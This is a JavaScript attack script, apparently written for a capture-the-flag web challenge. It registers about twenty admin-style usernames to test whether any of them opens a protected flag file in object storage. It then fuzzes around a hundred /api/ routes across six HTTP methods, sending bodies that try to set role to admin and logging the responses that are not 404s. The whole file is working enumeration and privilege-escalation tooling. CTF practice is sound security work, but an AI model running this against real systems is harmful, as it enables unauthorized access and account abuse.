import { req, login, register } from './cli.mjs';

const B = 'blog-assets-1250000000';
const codeOf = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 50)])[1];
async function rq(path, opt) {
  for (let i = 0; i < 3; i++) {
    try { return await req(path, opt); } catch { await new Promise(r => setTimeout(r, 100)); }
  }
  return { status: 0, text: '(netfail)', headers: {} };
}
const sidOf = r => (r.headers?.['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];

console.log('=== A. admin-ish usernames -> does /cos open? ===');
const names = ['admina', 'admin1', 'adminx', 'admin_', 'admin2026', 'adminadmin', 'myadmin', 'administer',
  'admino', 'AdminA', 'ADMIN', 'Admin', 'administrator1', 'root1', 'rootx', 'superadmin', 'adminroot',
  'isadmin', 'adminuser', 'theadmin'];
for (const u of names) {
  const p = 'Passw0rd!';
  let r = await rq('/api/register', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: u, password: p }) });
  let sid = sidOf(r);
  if (r.status === 409) { const l = await rq('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: u, password: p }) }); sid = sidOf(l); r = l; }
  if (!sid) { console.log(` ${String(r.status).padEnd(4)} ${u.padEnd(16)} no-sid ${r.text.slice(0, 40)}`); continue; }
  const me = await rq('/api/me', { sid });
  const cos = await rq(`/cos/${B}/flag-part2.txt`, { sid });
  console.log(` ${String(r.status).padEnd(4)} ${u.padEnd(16)} role=${(me.json?.role ?? '?').padEnd(8)} cos=${cos.status} ${codeOf(cos.text)}`);
}

console.log('\n=== B. /api/ route fuzz (6 methods) ===');
const words = ['me', 'login', 'logout', 'register', 'posts', 'post', 'user', 'users', 'admin', 'admins',
  'role', 'roles', 'flag', 'flags', 'cos', 'bucket', 'buckets', 'object', 'objects', 'file', 'files',
  'upload', 'download', 'export', 'backup', 'config', 'settings', 'env', 'secret', 'secrets', 'key', 'keys',
  'session', 'sessions', 'token', 'tokens', 'auth', 'whoami', 'profile', 'account', 'accounts', 'list',
  'all', 'search', 'query', 'debug', 'health', 'healthz', 'status', 'version', 'metrics', 'stats', 'log',
  'logs', 'note', 'notes', 'promote', 'upgrade', 'grant', 'sudo', 'elevate', 'setrole', 'update', 'edit',
  'patch', 'change', 'password', 'passwd', 'reset', 'verify', 'check', 'panel', 'dashboard', 'manage',
  'console', 'internal', 'private', 'part2', 'part', 'getflag', 'flag2', 'v1', 'v2', 'api', 'openapi',
  'swagger', 'docs', 'schema', 'export.json', 'dump', 'sql', 'exec', 'run', 'shell', 'cmd'];
const methods = ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS'];
let hits = [];
for (const w of words) {
  for (const m of methods) {
    const opt = { method: m };
    if (m === 'POST' || m === 'PUT' || m === 'PATCH') { opt.headers = { 'Content-Type': 'application/json' }; opt.body = '{"role":"admin","username":"admin"}'; }
    const r = await rq('/api/' + w, opt);
    if (!(r.status === 404 && /not found/.test(r.text))) hits.push([m, '/api/' + w, r.status, r.text.slice(0, 70).replace(/\s+/g, ' ')]);
  }
}
console.log(' hits:', hits.length);
for (const h of hits) console.log('  ', h[0].padEnd(7), String(h[2]).padEnd(4), h[1].padEnd(26), h[3]);
